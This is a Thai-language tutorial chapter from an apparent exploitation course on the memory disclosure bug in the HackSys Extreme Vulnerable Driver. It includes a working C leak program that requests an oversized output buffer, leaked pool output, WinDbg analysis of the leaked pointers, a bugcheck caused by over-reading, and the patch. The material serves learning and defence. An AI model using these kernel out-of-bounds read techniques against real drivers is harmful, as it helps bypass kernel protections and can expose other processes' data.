---
title: "HEVD: Memory Disclosure"
order: 40
draft: true
description: บัคที่ไม่ได้ให้เขียนอะไรเลย แค่ Driver ส่งข้อมูลกลับมาให้เยอะเกินไป กับสิ่งที่หลุดออกมาจาก Kernel Pool
credit:
  title: HackSys Extreme Vulnerable Driver
  url: https://github.com/hacksysteam/HackSysExtremeVulnerableDriver
  author: HackSys Team
cover: /images/pwnbook/windows/kernel-data-only/hevd-memory-disclosure/cover.png
downloads:
  - name: win-hevd-memory-disclosure.zip
    url: /downloads/pwnbook/windows/win-hevd-memory-disclosure.zip
author:
  name: Vicxyle
  url: https://github.com/accuratelyzVicxyle
---

> โจทย์ในบทนี้มาจาก [HackSys Extreme Vulnerable Driver (HEVD)](https://github.com/hacksysteam/HackSysExtremeVulnerableDriver) ของ [HackSys Team](https://hacksys.io/) ครับ

# บทนำ

ที่ผ่านมาเราหา address ใน `Kernel` ได้ง่ายมากครับ อยากได้ base ของ `nt` ก็ถาม `EnumDeviceDrivers` อยากอ่านอะไรก็ใช้ `read64` จากบัค Arbitrary Write

แต่ในบท [Windows Kernel Mitigations](/pwnbook/windows/kernel-fundamental/windows-kernel-mitigations/) เราเห็นแล้วว่าทางลัดแบบนั้นกำลังจะหายไป และ บัคจริงส่วนใหญ่ก็ไม่ได้ให้ `read64` มาฟรี ๆ

> 🤔 "แล้ว exploit จริงเขาได้ address ของ Kernel มาจากไหน ?"

จากบัคประเภท **`Memory Disclosure`** (หรือ **Information Leak**) ครับ คือบัคที่ `Kernel` **ส่งข้อมูลที่ไม่ควรส่ง** กลับมาให้ User บทนี้เราจะมาดูตัวที่ง่ายที่สุดกัน

ฝั่ง User เราเคยทำเรื่องเดียวกันไปแล้วในบท [Heap Leak](/pwnbook/windows/heap-based/heap-leak/) ครับ หลักการเหมือนกันเลย แค่ย้ายมาอยู่ใน `Pool`

----
# ช่องโหว่

```c title="MemoryDisclosureNonPagedPool.c" {3,10,15}
NTSTATUS TriggerMemoryDisclosureNonPagedPool(PVOID UserOutputBuffer, SIZE_T Size)
{
    PVOID KernelBuffer = NULL;

    __try
    {
        KernelBuffer = ExAllocatePoolWithTag(NonPagedPool, POOL_BUFFER_SIZE, POOL_TAG);   // [1]

        RtlFillMemory(KernelBuffer, POOL_BUFFER_SIZE, 0x41);                              // [2]
        ProbeForWrite(UserOutputBuffer, POOL_BUFFER_SIZE, __alignof(UCHAR));

#ifdef SECURE
        RtlCopyMemory(UserOutputBuffer, KernelBuffer, POOL_BUFFER_SIZE);
#else
        RtlCopyMemory(UserOutputBuffer, KernelBuffer, Size);                              // [3]
#endif

        ExFreePoolWithTag(KernelBuffer, POOL_TAG);
    }
    __except (EXCEPTION_EXECUTE_HANDLER) { ... }
}
```

- `[1]` ขอ memory จาก `NonPagedPool` ขนาด `POOL_BUFFER_SIZE` ซึ่งก็คือ `0x1f8` byte
- `[2]` เติม `0x41` (`A`) ให้เต็ม
- `[3]` copy กลับไปให้ User **ตามขนาดที่ User บอกมา**

`Size` มาจาก `OutputBufferLength` ซึ่งก็คือ argument ตัวที่ 6 ของ `DeviceIoControl` ครับ เรากำหนดเองได้เลย

ถ้าเราขอ `0x260` byte ล่ะ ? `Driver` ก็จะ copy `0x1f8` byte ที่เป็นของมัน แล้ว **อ่านเลยต่อไปอีก `0x68` byte** ซึ่งเป็น memory ของใครก็ไม่รู้ใน `Pool` ส่งกลับมาให้เราด้วย

นี่คือ overflow เหมือนกันครับ แต่เป็นฝั่ง **อ่าน** (บางคนเรียกว่า `Out-of-Bounds Read`)

```stack title="NonPagedPool"
buf+0x000 | KernelBuffer (0x1f8 byte) | "AAAA..." ของ HEVD เอง #gold
...
! buf+0x1f8 | ??? | ของ chunk ถัดไป ไม่ใช่ของเราแล้ว #red
! buf+0x200 | ??? | #red
! ... | ??? | อ่านต่อไปเรื่อย ๆ จนครบ Size #red
```

# ลอง leak ดู

`IOCTL` ของบัคนี้คือ `0x22203F` ครับ

```c title="leak.c" collapse={16-28} {43}
// leak.c : HEVD Memory Disclosure (NonPagedPool)
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <windows.h>
#include <psapi.h>

#define IOCTL_MEMORY_DISCLOSURE 0x22203F
#define BUFFER_SIZE 0x1f8               // ขนาดจริงของ KernelBuffer

typedef unsigned long long u64;

LPVOID drivers[1024];
DWORD  ndrivers;

// address นี้อยู่ใน Driver ตัวไหน (ใช้เช็คคำตอบเฉย ๆ)
const char *owner(u64 addr, u64 *base) {
    static char name[64];
    u64 best = 0;
    for (DWORD i = 0; i < ndrivers; i++) {
        u64 b = (u64)drivers[i];
        if (b <= addr && b > best) best = b;
    }
    if (!best || addr - best > 0x1200000) return NULL;
    GetDeviceDriverBaseNameA((LPVOID)best, name, sizeof(name));
    *base = best;
    return name;
}

int main(int argc, char **argv) {
    DWORD size = argc > 1 ? strtoul(argv[1], NULL, 16) : 0x400, ret = 0;
    u64  *out  = VirtualAlloc(NULL, 0x10000, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);

    HANDLE h = CreateFileA("\\\\.\\HackSysExtremeVulnerableDriver",
                           GENERIC_READ | GENERIC_WRITE, 0, NULL,
                           OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) { puts("[-] open failed"); return 1; }

    EnumDeviceDrivers(drivers, sizeof(drivers), &ndrivers);
    ndrivers /= sizeof(LPVOID);

    // ขอ output มากกว่าที่ KernelBuffer มีจริง
    DeviceIoControl(h, IOCTL_MEMORY_DISCLOSURE, NULL, 0, out, size, &ret, NULL);
    printf("[+] asked for 0x%lx bytes, KernelBuffer is only 0x%x\n", size, BUFFER_SIZE);

    for (DWORD off = BUFFER_SIZE; off + 8 <= size; off += 8) {
        u64 v = out[off / 8], base = 0;
        const char *drv = (v >> 47) == 0x1ffff ? owner(v, &base) : NULL;
        printf("+0x%03lx  %016llx", off, v);
        if (drv) printf("  <- %s + 0x%llx", drv, v - base);
        putchar('\n');
    }
    return 0;
}
```

โปรแกรมนี้ไม่มีอะไรเลยครับ เรียก `DeviceIoControl` ครั้งเดียว แล้วพิมพ์ข้อมูลที่ **เลย** `0x1f8` byte แรกออกมา

```text title="cmd" {4,7}
C:\pwn\hevd> leak.exe 260
[+] asked for 0x260 bytes, KernelBuffer is only 0x1f8
+0x1f8  418dc88b00063f84
+0x200  b3d1bcab071cc6cc
+0x208  0000000000000000
+0x210  0000000000000000
+0x218  ffffa2074bdd6fe9
+0x220  d31314244489c603
+0x228  21cb1b01e883c033
...
```

มีของหลุดออกมาจริง ๆ ด้วย และ ที่ `+0x218` หน้าตาเหมือน address ของ `Kernel` เลยครับ (`ffffa207...`)

# เราได้อะไรมา

ถ้าจำบท [Introduction to Kernel Pool](/pwnbook/windows/kernel-fundamental/introduction-to-kernel-pool/) ได้ chunk ขนาดนี้ถูกจัดการโดย `VS` allocator และ chunk ที่ **ว่าง** จะถูกเก็บไว้ใน tree เพื่อให้หาได้เร็ว

```text title="WinDbg"
lkd> dt nt!_HEAP_VS_CHUNK_FREE_HEADER
   +0x000 Header           : _HEAP_VS_CHUNK_HEADER
   +0x008 Node             : _RTL_BALANCED_NODE
lkd> dt nt!_RTL_BALANCED_NODE
   +0x000 Left             : Ptr64 _RTL_BALANCED_NODE
   +0x008 Right            : Ptr64 _RTL_BALANCED_NODE
   +0x010 ParentValue      : Uint8B
```

เอามาวางทับกับสิ่งที่เรา leak ได้ครับ

| offset | ค่าที่ได้ | คืออะไร |
|:---|:---|:---|
| `+0x1f8` | `418dc88b00063f84` | 8 byte ที่เหลือท้าย chunk ของเรา (ขยะเก่า) |
| `+0x200` | `b3d1bcab071cc6cc` | `Header` ของ chunk ว่างตัวถัดไป (ถูกเข้ารหัสไว้) |
| `+0x208` | `0` | `Node.Left` |
| `+0x210` | `0` | `Node.Right` |
| `+0x218` | `ffffa2074bdd6fe9` | `Node.ParentValue` |

`ParentValue` คือ pointer ไปหา node พ่อใน tree ครับ (bit ล่างสุดถูกยืมไปเก็บสีของ node เลยต้องล้างออก เหลือ `ffffa2074bdd6fe8`) ลองไปดูที่นั่นด้วย `WinDbg`

```text title="WinDbg" {2}
lkd> dq ffffa2074bdd6fe0 L4
ffffa207`4bdd6fe0  b3d1bc94`08d9ca53 ffffa207`4bdd6e18
ffffa207`4bdd6ff0  00000000`00000000 00000000`00000000
```

ที่ `...6fe0` มี `Header` ที่ขึ้นต้นด้วย `b3d1bc` เหมือนกับตัวที่เรา leak ได้เลย และ ถัดไป 8 byte (`...6fe8`) ก็คือ `Node` ของมัน เพราะฉะนั้นแล้วสิ่งที่เราได้มาคือ **address ของ chunk ว่างอีกตัวหนึ่งใน `NonPagedPool`** ครับ

```memory
id: leak-vs
title: ถัดจาก KernelBuffer
caption: `Driver` ขอ `0x1f8` byte เติม `A` จนเต็ม ส่วนที่อยู่ถัดไปเป็น chunk ว่างของ `VS` allocator
[NonPagedPool]
buf+0x000 | AAAAAAAA... | KernelBuffer #gold
buf+0x200 | Header | chunk ว่างตัวถัดไป
buf+0x208 | Left = 0 |
buf+0x210 | Right = 0 |
buf+0x218 | ParentValue | ชี้ไปหา chunk ว่างอีกตัว
--- ถ้าขอ `Size` = `0x1f8` พอดี `Driver` copy แค่ของตัวเอง ไม่มีอะไรหลุด
buf+0x000 #green
--- ขอ `0x260` `memcpy` อ่านเลยเข้าไปใน header ของ chunk ถัดไป
buf+0x200 #red
buf+0x208 #red
buf+0x210 #red
buf+0x218 #red
--- ค่าที่ `+0x218` คือ address จริงใน `NonPagedPool` หลุดออกมาถึงมือ User
buf+0x218 = 0xffffa2074bdd6fe9 | address ใน Kernel Pool #red
```

> 🤔 "แล้วพวก `d31314244489c603` ที่อยู่ถัดลงไปล่ะ ?"

นั่นคือขยะเก่าครับ เป็นข้อมูลของใครสักคนที่เคยใช้ memory ตรงนั้น แล้ว free ไปโดยไม่ได้ล้าง (เหมือนที่เราเจอในบท `Uninitialized Variable`) ผมรัน 6 ครั้ง ค่าพวกนี้เปลี่ยนทุกครั้ง แต่ `+0x218` ได้ค่าเดิมทั้ง 6 ครั้ง

> [!NOTE]
> ค่าที่ leak ได้ขึ้นกับสภาพของ `Pool` ตอนนั้นนะครับ ผมลองอีกทีหลังจากเครื่องทำงานไปสักพัก chunk ถัดไปกลายเป็น root ของ tree แทน (`Left` / `Right` มีค่า ส่วน `ParentValue` เป็น `0`) ได้ address ใน `Pool` เหมือนกัน แต่อยู่คนละช่อง

# อย่าโลภ

ถ้าขอ `0x260` แล้วได้ ขอ `0x1000` ไปเลยก็น่าจะได้เยอะกว่าสิ ?

ผมลองแล้วครับ

```text title="WinDbg (crash dump)" {1,2}
Bugcheck code 00000050
Arguments ffffd40f`a1565000 00000000`00000000 fffff806`56d91265 00000000`00000002
```

จอฟ้า `PAGE_FAULT_IN_NONPAGED_AREA` (`0x50`) ครับ 555

| argument | ค่า | ความหมาย |
|:---|:---|:---|
| 1 | `ffffd40fa1565000` | address ที่อ่านแล้วพัง ลงท้ายด้วย `000` คือ **ขอบของ page พอดี** |
| 2 | `0` | เป็นการ **อ่าน** |
| 3 | `fffff80656d91265` | คนที่อ่านอยู่ที่ `HEVD + 0x1265` (ตอนนั้น `HEVD` อยู่ที่ `fffff80656d90000` และ `HEVD!memcpy` เริ่มที่ `HEVD + 0x11c0`) |

`memcpy` อ่านไปเรื่อย ๆ จนข้ามขอบ page ไปเจอ page ที่ **ไม่มี memory จริงรองรับ** ครับ

> 🤔 "แต่โค้ดมี `__try` / `__except` ครอบอยู่นี่ ทำไมยังจอฟ้า ?"

เหตุผลเดียวกับที่เตือนไว้ในบท [Arbitrary Write](/pwnbook/windows/kernel-data-only/hevd-arbitrary-write/) ครับ `__try` จับได้เฉพาะ fault ที่เกิดกับ address **ฝั่ง User** (เช่นเราส่ง pointer มั่ว ๆ ไปให้) ส่วน fault ที่เกิดกับ address ฝั่ง `Kernel` Windows ถือว่า `Kernel` พังไปแล้ว และ เลือกจอฟ้าทันที

> [!CAUTION]
> เราไม่รู้ว่า `KernelBuffer` อยู่ห่างจากขอบ page เท่าไหร่ เพราะฉะนั้นแล้วขอเกินให้ **น้อยที่สุดเท่าที่ต้องใช้** ครับ บน Lab ของผม `0x260` ถึง `0x3e8` ผ่านทุกครั้งที่ลอง ส่วน `0x1000` จอฟ้าในครั้งแรกเลย

# เอาไปใช้ทำอะไร

ตรง ๆ เลยนะครับ address ที่เราได้จากบทนี้ **ยังเอาไปทำ exploit ต่อไม่ได้ทันที** มันบอกแค่ว่า `NonPagedPool` อยู่แถวไหน ไม่ได้บอก base ของ `nt`

ใน exploit จริง ขั้นต่อไปคือการ **จัด `Pool`** (เหมือนที่เรา spray ในบท [Use After Free](/pwnbook/windows/kernel-stack-based/hevd-use-after-free/)) ให้ของที่อยู่ถัดจาก buffer เป็น object ที่เราเลือกเอง เช่น object ที่มี pointer ชี้กลับเข้าไปใน `nt` พอ leak ออกมาก็ลบ offset แล้วได้ base ของ `nt` โดยไม่ต้องพึ่ง `EnumDeviceDrivers` เลย

| ของที่ leak ได้ | เอาไปใช้ทำอะไร |
|:---|:---|
| address ใน `Pool` | รู้ว่า object ปลอมของเราอยู่ที่ไหน (ใช้กับ `Use After Free`, `Pool Overflow`) |
| pointer เข้าไปใน `nt` หรือ `Driver` | คำนวณ base เพื่อหา gadget (ผ่าน `KASLR`) |
| `Stack Cookie` | ผ่าน `/GS` เหมือนบท [Stack Buffer Overflow (GS)](/pwnbook/windows/kernel-data-only/hevd-stack-buffer-overflow-gs/) |
| ข้อมูลของ Process อื่น | รหัสผ่าน, key (ไม่ต้อง exploit ต่อก็เป็นช่องโหว่แล้ว) |

> [!NOTE]
> ส่วนของการจัด `Pool` เพื่อ leak pointer ของ `nt` ผมไม่ได้ทำในบทนี้นะครับ `KernelBuffer` ตัวนี้อยู่ใน `NonPagedPool` แบบเก่า (รันได้) ซึ่ง object ของ Windows เองแทบไม่ใช้แล้ว การหา object มาวางข้าง ๆ เลยเป็นเรื่องที่ต้องศึกษาแยกอีกที

# วิธีแก้

ดูจาก `#ifdef SECURE` ได้เลยครับ copy แค่ขนาดของ buffer ตัวเอง ไม่ใช่ขนาดที่ User ขอมา

```c del={1} ins={2}
RtlCopyMemory(UserOutputBuffer, KernelBuffer, Size);
RtlCopyMemory(UserOutputBuffer, KernelBuffer, POOL_BUFFER_SIZE);
```

กฎคือ **ขนาดที่ใช้ copy ต้องมาจากฝั่งที่เป็นเจ้าของ buffer** ครับ ตอน copy เข้า (บท `Stack Buffer Overflow`) ต้องใช้ขนาดของ buffer ใน `Kernel` ตอน copy ออกก็ต้องใช้ขนาดของ buffer ใน `Kernel` เหมือนกัน ถ้าปล่อยให้ User เป็นคนบอก ขาเข้าจะกลายเป็น overflow ขาออกจะกลายเป็น leak

# สรุป

- `Memory Disclosure` คือบัคที่ `Kernel` ส่งข้อมูลกลับมาเกินกว่าที่ควร ไม่ได้ให้เขียนอะไร แต่เป็นจุดเริ่มต้นของ exploit สมัยใหม่แทบทุกตัว
- `HEVD` copy ออกตาม `OutputBufferLength` ที่เรากำหนดเอง เลยอ่านเลย `KernelBuffer` เข้าไปใน chunk ถัดไป
- สิ่งที่หลุดออกมาคือ header ของ chunk ว่าง ซึ่งมี pointer ของ tree ที่ `VS` allocator ใช้ และ ขยะเก่าที่ยังไม่ได้ล้าง
- อ่านเลยขอบ page ที่ไม่มี memory รองรับ = จอฟ้า `0x50` และ `__try` ช่วยไม่ได้
- address ใน `Pool` อย่างเดียวยังไม่พอทำ exploit ต้องจัด `Pool` ให้ของที่อยู่ข้าง ๆ มีค่ากว่านี้

ประมาณนี้ครับ!
